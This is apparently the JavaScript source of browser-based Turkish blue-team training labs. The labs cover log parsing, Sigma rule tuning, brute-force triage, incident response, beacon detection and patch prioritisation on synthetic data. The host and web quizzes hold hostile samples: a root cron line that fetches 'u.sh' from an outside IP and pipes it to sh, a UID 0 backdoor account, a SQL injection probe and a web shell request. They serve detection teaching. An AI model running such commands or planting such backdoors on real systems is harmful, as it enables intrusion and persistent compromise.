// Blue team track labs. Synthetic events only; everything runs in the browser.
(() => {
  const { ALGOS, el, slider, button, panel, box, table } = window.LAB;

  const check = (parent, label, checked, onChange) => {
    const wrap = el('label', 'check'), input = el('input');
    input.type = 'checkbox'; input.checked = checked; input.onchange = onChange;
    wrap.append(input, ' ' + label); parent.append(wrap);
    return input;
  };
  const choice = (parent, label, options, onChange) => {
    const s = el('select');
    s.setAttribute('aria-label', label); s.style.maxWidth = '100%';
    options.forEach(([value, text]) => s.append(new Option(text, value)));
    s.onchange = onChange; parent.append(s);
    return s;
  };
  const num = (v, digits = 0) => v.toLocaleString('tr', { maximumFractionDigits: digits });
  const bar = (label, value, max, text, over) => {
    const row = el('div', 'bar'), fill = el('i', over ? 'over' : ''); fill.style.width = `${max ? Math.min(100, 100 * value / max) : 0}%`;
    row.append(el('span', '', label), fill, el('span', '', text)); return row;
  };
  const code = text => { const p = el('pre', 'out', text); p.style.overflowWrap = 'anywhere'; return p; };

  ALGOS.mavi_log = root => {
    const { c, out, say } = panel(root);
    const lines = [
      '2026-03-10T09:25:00+03:00 web01 sshd[1300]: Failed password for invalid user admin from 203.0.113.45 port 50000 ssh2',
      '2026-03-10T09:26:30+03:00 web01 sshd-session[1400]: Accepted password for deploy from 203.0.113.45 port 50100 ssh2',
      '2026-03-10T09:27:30+03:00 web01 sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -m svc-yedek',
      '198.51.100.7 - - [10/Mar/2026:09:21:40 +0300] "GET /.env HTTP/1.1" 404 512 "-" "curl/8.5.0"',
    ];
    const line = choice(c, 'log satırı', [['0', 'SSH: hatalı giriş'], ['1', 'SSH: başarılı giriş (yeni OpenSSH)'], ['2', 'sudo komutu'], ['3', 'web erişim logu']], () => draw());
    const utc = check(c, 'saati UTC’ye çevir', true, () => draw());
    const old = check(c, 'eski desen: yalnız “sshd[” tanır', false, () => draw());
    const time = text => utc.checked ? new Date(text).toISOString().replace('.000', '') : text;
    function parse(raw) {
      let m;
      const ssh = old.checked ? /^(\S+) (\S+) sshd\[\d+\]: / : /^(\S+) (\S+) sshd(?:-session)?\[\d+\]: /;
      if ((m = raw.match(ssh))) {
        const r = raw.slice(m[0].length).match(/^(Accepted|Failed) (\S+) for (?:invalid user )?(\S+) from (\S+)/);
        return { zaman: time(m[1]), host: m[2], olay: r[1] === 'Accepted' ? 'giris_basarili' : 'giris_hatali', kullanici: r[3], ip: r[4], yontem: r[2] };
      }
      if ((m = raw.match(/^(\S+) (\S+) sudo: +(\S+) : .*COMMAND=(.+)$/))) return { zaman: time(m[1]), host: m[2], olay: 'sudo', kullanici: m[3], komut: m[4] };
      if ((m = raw.match(/^(\S+) \S+ \S+ \[(\d+)\/Mar\/(\d+):([\d:]+) \+0300\] "(\S+) (\S+) [^"]*" (\d+)/)))
        return { zaman: utc.checked ? time(`${m[3]}-03-${m[2]}T${m[4]}+03:00`) : `${m[2]}/Mar/${m[3]}:${m[4]} +0300`, olay: 'http', ip: m[1], metot: m[5], yol: m[6], kod: m[7] };
      return null;
    }
    function draw() {
      const raw = lines[Number(line.value)], fields = parse(raw);
      out.replaceChildren(el('b', '', 'Ham satır'), code(raw), fields ? table(['alan', 'değer'], Object.entries(fields)) : box('ayrıştırıcı', ['desen uymadı: olay kayboldu']));
      say.textContent = !fields ? 'Satır hata vermeden atlandı. Bu girişe bakan hiçbir arama ve alarm onu görmez; atlanan satır sayısını her zaman ölç.'
        : utc.checked ? 'Farklı biçimler aynı alan adlarına ve aynı saat dilimine indi: artık birlikte sıralanıp aranabilir.'
        : 'Yerel saat korunuyor. Başka dilimde yazan bir kaynakla birleştirirsen olayların sırası yanlış görünebilir.';
    }
    draw();
  };

  // [minute, event, user, ip]
  const events = [
    ...Array.from({ length: 20 }, (_, i) => [i * 2, 'giris_hatali', 'yedek', '192.0.2.50']),
    ...['admin', 'root', 'test', 'oracle', 'git', 'ubuntu', 'postgres', 'deploy'].map(u => [25, 'giris_hatali', u, '203.0.113.45']),
    [26, 'giris_basarili', 'deploy', '203.0.113.45'], [11, 'giris_hatali', 'ayse', '192.0.2.10'],
    [12, 'giris_basarili', 'ayse', '192.0.2.10'], [28, 'giris_basarili', 'ayse', '192.0.2.10'],
  ];

  ALGOS.mavi_arama = root => {
    const { c, out, say } = panel(root);
    const kind = choice(c, 'olay süzgeci', [['', 'tüm olaylar'], ['giris_hatali', 'olay = giris_hatali'], ['giris_basarili', 'olay = giris_basarili']], () => draw());
    const by = choice(c, 'gruplama', [['', 'gruplama yok'], ['3', 'ip’ye göre'], ['2', 'kullanıcıya göre'], ['1', 'olaya göre']], () => draw());
    const from = slider(c, 'başlangıç dakikası', 0, 40, 0, () => draw());
    function draw() {
      const key = by.value, hits = events.filter(e => (!kind.value || e[1] === kind.value) && e[0] >= from());
      const name = { 1: 'olay', 2: 'kullanici', 3: 'ip' }[key];
      const where = [kind.value && `olay = '${kind.value}'`, from() && `dakika >= ${from()}`].filter(Boolean).join(' AND ');
      const query = `SELECT ${key ? `${name}, count(*) AS adet, count(DISTINCT kullanici) AS kullanici_sayisi` : '*'} FROM logs${where ? ` WHERE ${where}` : ''}${key ? ` GROUP BY ${name} ORDER BY adet DESC` : ''}`;
      let view;
      if (key) {
        const groups = new Map();
        hits.forEach(e => { const g = groups.get(e[Number(key)]) || [0, new Set()]; g[0]++; g[1].add(e[2]); groups.set(e[Number(key)], g); });
        view = table([name, 'adet', 'farklı kullanıcı'], [...groups].sort((a, b) => b[1][0] - a[1][0]).map(([k, g]) => [k, g[0], g[1].size]));
      } else view = table(['dakika', 'olay', 'kullanici', 'ip'], hits.slice(0, 10));
      out.replaceChildren(code(query), view);
      say.textContent = !hits.length ? 'Sonuç yok. Boş sonuç “olay yok” demek değildir: zaman aralığını, alan adını ve log akışını kontrol et.'
        : key === '3' ? `${hits.length} olay. Adet sütunu en gürültülü adresi, farklı kullanıcı sütunu hesap tarayan adresi öne çıkarır.`
        : key ? `${hits.length} olay gruplandı.` : `${hits.length} olayın ilk ${Math.min(10, hits.length)} tanesi. Ham listede örüntü zor görünür; grupla.`;
    }
    draw();
  };

  ALGOS.mavi_attack = root => {
    const { c, out, say } = panel(root);
    const cases = [
      ['Bir adres 1 dakikada 8 farklı hesaba birer parola denedi.', 'TA0006', 'T1110.003 Password Spraying'],
      ['Bir adres /.env, /.git/config, /wp-login.php gibi yolları sırayla istedi.', 'TA0043', 'T1595.003 Wordlist Scanning'],
      ['sudo ile svc-yedek adında yeni bir yerel hesap açıldı.', 'TA0003', 'T1136.001 Create Account: Local Account'],
      ['Saldırgan, bulduğu parolayla dışarıdan SSH oturumu açtı.', 'TA0001', 'T1078.003 Valid Accounts: Local Accounts'],
    ];
    const tactics = [['', 'taktik seç'], ['TA0043', 'Reconnaissance (keşif)'], ['TA0001', 'Initial Access (ilk erişim)'], ['TA0003', 'Persistence (kalıcılık)'], ['TA0006', 'Credential Access (kimlik bilgisi)'], ['TA0010', 'Exfiltration (veri sızdırma)']];
    const which = choice(c, 'gözlem', cases.map((x, i) => [i, `gözlem ${i + 1}`]), () => { guess.selectedIndex = 0; draw(); });
    const guess = choice(c, 'taktik', tactics, () => draw());
    function draw() {
      const [text, answer, technique] = cases[Number(which.value)], right = guess.value === answer;
      out.replaceChildren(box('gözlem', [text], 'acc'), box('teknik', [right ? technique : '?']));
      say.textContent = !guess.value ? 'Saldırganın bu adımda neyi başarmaya çalıştığını seç: taktik “neden”, teknik “nasıl” sorusudur.'
        : right ? `Doğru: ${answer}, ${technique}.${answer === 'TA0001' ? ' T1078 birden çok taktikte geçer (kalıcılık, yetki yükseltme, gizlenme); burada amaç içeri girmek.' : ''}`
        : 'Bu değil. Bu adım bitince saldırganın elinde ne olduğunu düşün.';
    }
    draw();
  };

  // [user, command, malicious]
  const commands = [
    ['deploy', '/usr/sbin/useradd -m svc-yedek', true], ['mehmet', '/usr/sbin/adduser --system gizli', true],
    ['ansible', '/usr/sbin/useradd -m uygulama', false], ['ayse', '/usr/bin/apt update', false],
    ['ayse', '/usr/bin/grep useradd /var/log/auth.log', false], ['mehmet', '/usr/bin/systemctl restart nginx', false],
  ];

  ALGOS.mavi_sigma = root => {
    const { c, out, say } = panel(root);
    const mode = choice(c, 'değiştirici', [['contains', 'komut|contains: useradd'], ['slash', 'komut|contains: /useradd'], ['path', 'komut|startswith: /usr/sbin/'], ['exact', 'komut: useradd (tam eşitlik)']], () => draw());
    const adduser = check(c, 'listeye adduser ekle', false, () => draw());
    const filter = check(c, 'filter: kullanici = ansible', false, () => draw());
    function draw() {
      const words = adduser.checked ? ['useradd', 'adduser'] : ['useradd'];
      const match = ([user, cmd]) => !(filter.checked && user === 'ansible') && words.some(w =>
        mode.value === 'contains' ? cmd.includes(`${w} `) : mode.value === 'slash' ? cmd.includes(`/${w} `) : mode.value === 'path' ? cmd.startsWith(`/usr/sbin/${w} `) : cmd === w);
      const rows = commands.map(e => { const m = match(e); return [e[0], e[1], m && e[2] ? 'doğru alarm' : m ? 'YANLIŞ alarm' : e[2] ? 'KAÇTI' : '']; });
      const count = t => rows.filter(r => r[2] === t).length;
      const value = words.map(w => mode.value === 'contains' ? `'${w} '` : mode.value === 'slash' ? `'/${w} '` : mode.value === 'path' ? `/usr/sbin/${w} ` : w);
      const field = mode.value === 'contains' || mode.value === 'slash' ? 'komut|contains' : mode.value === 'path' ? 'komut|startswith' : 'komut';
      out.replaceChildren(code(`detection:\n  selection:\n    ${field}:\n${value.map(v => `      - ${v}`).join('\n')}\n${filter.checked ? '  filter:\n    kullanici: ansible\n  condition: selection and not filter' : '  condition: selection'}`),
        table(['kullanici', 'komut', 'sonuç'], rows));
      const tp = count('doğru alarm'), fp = count('YANLIŞ alarm'), miss = count('KAÇTI');
      say.textContent = `Doğru ${tp}, yanlış ${fp}, kaçan ${miss}. ` + (!tp ? 'Tam eşitlik gerçek komut satırında neredeyse hiç tutmaz.'
        : miss ? 'Aynı işi yapan başka komutu da düşün.' : fp ? (mode.value === 'contains' ? 'Kelimenin komutta geçmesi yetmez: çalışan programa bak. Planlı otomasyonu da dar bir süzgeçle ayır.' : 'Planlı otomasyonu dar bir süzgeçle ayır.')
        : 'Bu örnekte temiz. Gerçekte usermod, vipw ya da /etc/passwd düzenlemesi bu kuralı atlar; süzülen ansible hesabı ele geçerse de sessiz kalır.');
    }
    draw();
  };

  // source: [label, malicious, failures as [minute, user]]
  const sources = [
    ['192.0.2.50 eski parolalı betik', false, Array.from({ length: 60 }, (_, i) => [i, 'yedek'])],
    ['192.0.2.99 ofis çıkışı (NAT)', false, ['ayse', 'mehmet', 'can', 'ece'].map((u, i) => [i, u])],
    ['203.0.113.45 hızlı püskürtme', true, ['admin', 'root', 'test', 'oracle', 'git', 'ubuntu', 'postgres', 'deploy'].map((u, i) => [20 + i / 10, u])],
    ['203.0.113.80 yavaş püskürtme', true, ['admin', 'root', 'test', 'git', 'deploy', 'www'].map((u, i) => [i * 10, u])],
  ];

  ALGOS.mavi_triage = root => {
    const { c, out, say } = panel(root);
    const metric = choice(c, 'ölçüt', [['count', 'hatalı giriş sayısı'], ['users', 'farklı kullanıcı sayısı']], () => draw());
    const window = slider(c, 'pencere (dakika)', 1, 60, 5, () => draw());
    const limit = slider(c, 'eşik', 2, 20, 5, () => draw());
    function draw() {
      const rows = sources.map(([name, bad, list]) => {
        const peak = Math.max(...list.map(([t]) => {
          const inside = list.filter(([x]) => x <= t && x > t - window());
          return metric.value === 'count' ? inside.length : new Set(inside.map(e => e[1])).size;
        }));
        const alarm = peak >= limit();
        return [name, peak, alarm ? (bad ? 'doğru alarm' : 'YANLIŞ alarm') : bad ? 'KAÇTI' : 'sessiz'];
      });
      const count = t => rows.filter(r => r[2] === t).length;
      out.replaceChildren(table(['kaynak', 'penceredeki en yüksek değer', 'sonuç'], rows));
      say.textContent = `Doğru ${count('doğru alarm')}, yanlış ${count('YANLIŞ alarm')}, kaçan ${count('KAÇTI')}. ` +
        (count('KAÇTI') ? 'Eşik ya da pencere saldırganın hızına göre dar. ' : '') + (count('YANLIŞ alarm') ? 'Yanlış alarm analistin zamanını yer ve gerçek alarmı gömer.' : '');
    }
    draw();
  };

  ALGOS.mavi_olay = root => {
    const { c, out, say } = panel(root);
    const actions = {
      kanit: 'logları ve oturum listesini kopyala, özetini al',
      hesap: 'deploy hesabını devre dışı bırak',
      oturum: 'açık oturumlarını sonlandır',
      ip: 'saldırgan IP’sini engelle',
      arka: 'svc-yedek hesabını kaldır',
      anahtar: 'parola ve anahtarları değiştir',
      kapat: 'sunucuyu kapat',
    };
    let done = [];
    Object.entries(actions).forEach(([key, label]) => button(c, label, () => { if (!done.includes(key)) done.push(key); draw(); }, 'ghost'));
    button(c, 'Sıfırla', () => { done = []; draw(); });
    function draw() {
      const has = k => done.includes(k), before = (a, b) => has(a) && (!has(b) || done.indexOf(a) < done.indexOf(b));
      const notes = [];
      if (has('kapat') && !before('kanit', 'kapat')) notes.push('kanıt almadan kapattın: bellek, açık bağlantılar ve oturumlar kayboldu');
      if (has('arka') && !before('kanit', 'arka')) notes.push('hesabı kanıt almadan sildin: ne yaptığını gösteren izler azaldı');
      const open = [!has('hesap') && !has('kapat') && 'deploy ile yeniden girilebilir', !has('oturum') && !has('kapat') && 'açık oturum sürüyor',
        !has('arka') && 'arka kapı hesabı duruyor', !has('anahtar') && 'sızan parola hâlâ geçerli',
        !has('ip') && !has('kapat') && 'kaynak adres engelli değil'].filter(Boolean);
      out.replaceChildren(box('yaptıkların (sırayla)', done.length ? done.map((k, i) => `${i + 1}. ${actions[k]}`) : ['henüz yok'], 'acc'),
        box('açık kalanlar', open.length ? open : ['bu modelde yok']));
      say.textContent = !done.length ? 'Alarm: deploy hesabına püskürtme sonrası giriş yapıldı ve yeni bir hesap açıldı. Sırayı sen seç.'
        : notes.length ? `Dikkat: ${notes.join('; ')}.`
        : has('ip') && done.length === 1 ? 'Yalnız IP engeli yetmez: saldırgan başka adresten aynı parolayla gelir.'
        : open.length ? `Sürüyor: ${open.length} açık nokta.`
        : 'Sınırlandırma ve temizlik tamam. Sırada: güvenilir kaynaktan doğrulama ya da yeniden kurulum, izleme ve rapor.';
    }
    draw();
  };

  ALGOS.mavi_host = root => {
    const { c, out, say } = panel(root);
    const items = [
      ['17 3 * * * root /usr/local/bin/backup.sh', false, 'bilinen yoldaki gece yedeği; yine de betiğin içeriğini doğrula.'],
      ['*/5 * * * * root curl -s http://198.51.100.7/u.sh | sh', true, 'beş dakikada bir internetten kod indirip root olarak çalıştırıyor.'],
      ['svc-yedek:x:0:0::/var/tmp/.y:/bin/bash', true, 'UID 0: adı ne olursa olsun root yetkisinde ikinci hesap.'],
      ['ExecStart=/usr/bin/app --port 8080', false, 'paket yolundan çalışan uygulama servisi.'],
      ['ExecStart=/tmp/.cache-d  (dbus-helper.service)', true, 'sistem adı taklidi, /tmp altında gizli dosya.'],
    ];
    const pick = choice(c, 'Bulgu', items.map(([text], i) => [i, text]), () => { answer = null; draw(); });
    let answer = null;
    button(c, 'Şüpheli', () => { answer = true; draw(); }, 'ghost');
    button(c, 'Normal görünüyor', () => { answer = false; draw(); }, 'ghost');
    function draw() {
      const [text, bad, why] = items[pick.value];
      out.replaceChildren(code(text));
      say.textContent = answer === null ? 'Kararını ver: bu satır kalıcılık izi mi?' : `${answer === bad ? 'Doğru' : 'Yanlış'}: ${why}`;
    }
    draw();
  };
  ALGOS.mavi_beacon = root => {
    const { c, out, say } = panel(root);
    const gap = slider(c, 'Ortalama aralık (sn)', 10, 300, 60, () => draw());
    const jitter = slider(c, 'Sapma (aralığın %)', 0, 100, 10, () => draw());
    function draw() {
      const n = 40, mean = gap(), spread = jitter() / 100;
      // A fixed pseudo-random pattern in [-1, 1], so the picture does not flicker.
      const gaps = Array.from({ length: n }, (_, i) => mean * (1 + spread * Math.sin(i * i * 1.7 + 3)));
      const avg = gaps.reduce((a, b) => a + b, 0) / n;
      const sd = Math.sqrt(gaps.reduce((a, b) => a + (b - avg) ** 2, 0) / n);
      const variation = sd / avg, max = Math.max(...gaps) * 1.1;
      out.replaceChildren(...gaps.slice(0, 12).map((g, i) => bar(`#${i + 1}`, g, max, `${num(g, 0)} sn`, false)),
        bar('değişkenlik (sd / ort)', Math.min(variation, 1), 1, num(variation, 2), variation < 0.3));
      say.textContent = variation < 0.3 ? 'Aralıklar düzenli: insan tarayıcısı böyle değildir, beacon adayı. Eşik 0,3.'
        : 'Aralıklar düzensiz: insan trafiğine benziyor. Saldırgan sapmayı artırarak bu kontrolden kaçabilir; tek başına yetmez.';
    }
    draw();
  };
  ALGOS.mavi_web = root => {
    const { c, out, say } = panel(root);
    const items = [
      ['GET /urun/101  200  Firefox', false, 'sıradan ürün sayfası isteği.'],
      ['GET /search?q=how+to+use+union+select+in+sql  200', false, 'kelime desen ile eşleşir ama arama kutusuna yazılmış bir cümle; cevap normal ve hata yok. Kural burada yanlış alarm verir.'],
      ["GET /api/items?id='+OR+1=1--  500", true, 'SQL injection denemesi; sunucunun 500 vermesi girdinin sorguya ulaştığını düşündürür, hemen incele.'],
      ['GET /.env  404  (aynı adresten 96 kez, her seferinde farklı yol)', true, 'tarama: var olmayan yolları sırayla deniyor.'],
      ['GET /uploads/avatar.php?cmd=id  200  (az önce bir dosya yüklenmişti)', true, 'yükleme klasöründe çalışan betik: olası web shell, yüklemeyi yapan adresle birlikte bak.'],
      ['POST /login  401  (bir kullanıcı, bir kez)', false, 'tek başarısız giriş olağan; ancak aynı adresten çok sayıda olursa ders 5’teki eşiğe bak.'],
    ];
    const pick = choice(c, 'İstek', items.map(([text], i) => [i, text]), () => { answer = null; draw(); });
    let answer = null;
    button(c, 'Şüpheli', () => { answer = true; draw(); }, 'ghost');
    button(c, 'Normal görünüyor', () => { answer = false; draw(); }, 'ghost');
    function draw() {
      const [text, bad, why] = items[pick.value];
      out.replaceChildren(code(text));
      say.textContent = answer === null ? 'Kararını ver: bu istek şüpheli mi?' : `${answer === bad ? 'Doğru' : 'Yanlış'}: ${why}`;
    }
    draw();
  };
  ALGOS.mavi_kimlik = root => {
    const { c, out, say } = panel(root);
    const items = [
      ['ayse: İstanbul → Ankara, 30 dk arayla, aynı dizüstü', false, 'yaklaşık 700 km/sa: hızlı ama eşiğin altında; aynı cihaz, olağan bir iş gezisi ya da konum yanlışlığı olabilir.'],
      ['can: İstanbul → Frankfurt, 1 sa arayla, aynı cihaz, şirket VPN’i', false, 'konum VPN çıkışından gelir; cihaz aynı. İmkânsız seyahat kuralının bilinen yanlış alarmı.'],
      ['deniz: İstanbul’da telefon, 15 dk sonra Singapur’da bilinmeyen cihaz', true, 'yeni cihaz ve fiziksel olarak imkânsız hız: kimlik bilgisi çalınmış olabilir.'],
      ['elif: 9 reddedilen MFA bildirimi, sonra Lagos’tan onay', true, 'MFA yorgunluğu: kullanıcı bıkıp onaylamış olabilir. Onayı iptal et, oturumları kapat, kullanıcıyla ara.'],
      ['bilinmeyen cihaz: 6 farklı kullanıcıya birer başarısız giriş', true, 'parola püskürtme: tek parola, çok hesap; hesap kilitleme eşiğine takılmamak için yavaş yapılır.'],
      ['mert: oturum Lagos’taki bilinmeyen cihazda kullanıldı, o cihazdan giriş kaydı yok', true, 'oturum belirteci çalınmış olabilir: giriş olayı olmadan oturum kullanımı. Oturumu geçersiz kıl.'],
    ];
    const pick = choice(c, 'Olay', items.map(([text], i) => [i, text]), () => { answer = null; draw(); });
    let answer = null;
    button(c, 'Şüpheli', () => { answer = true; draw(); }, 'ghost');
    button(c, 'Normal görünüyor', () => { answer = false; draw(); }, 'ghost');
    function draw() {
      const [text, bad, why] = items[pick.value];
      out.replaceChildren(code(text));
      say.textContent = answer === null ? 'Kararını ver: bu olay şüpheli mi?' : `${answer === bad ? 'Doğru' : 'Yanlış'}: ${why}`;
    }
    draw();
  };
  ALGOS.mavi_zafiyet = root => {
    const { c, out, say } = panel(root);
    const cvss = slider(c, 'CVSS puanı', 0, 10, 7.5, () => draw());
    const epss = slider(c, 'EPSS (%)', 0, 100, 5, () => draw());
    const kev = check(c, 'KEV listesinde', false, () => draw());
    const net = check(c, 'internete açık varlık', false, () => draw());
    const crit = check(c, 'kritik varlık', false, () => draw());
    function draw() {
      const v = cvss(), e = epss() / 100;
      let days, why;
      if (kev.checked) [days, why] = [7, 'bilinen biçimde sömürülüyor (KEV)'];
      else if (e >= 0.5) [days, why] = [14, `sömürülme olasılığı yüksek (EPSS %${epss()})`];
      else if (net.checked && v >= 9) [days, why] = [14, 'internete açık ve kritik puan'];
      else if ((net.checked || crit.checked) && v >= 7) [days, why] = [30, 'yüksek puan, açık ya da kritik varlık'];
      else if (crit.checked && e >= 0.1) [days, why] = [30, 'kritik varlık, bir miktar sömürülme olasılığı'];
      else [days, why] = [90, 'olağan döngü'];
      out.replaceChildren(bar('CVSS', v, 10, String(v), false), bar('EPSS', e, 1, `%${epss()}`, e >= 0.5), bar('yama süresi', 90 - days, 90, `${days} gün`, days <= 14));
      say.textContent = `Süre: ${days} gün, çünkü ${why}. (Örnek politika; kendi kuruluşunun süresini kendi risk kabulüyle belirle.)`;
    }
    draw();
  };
})();
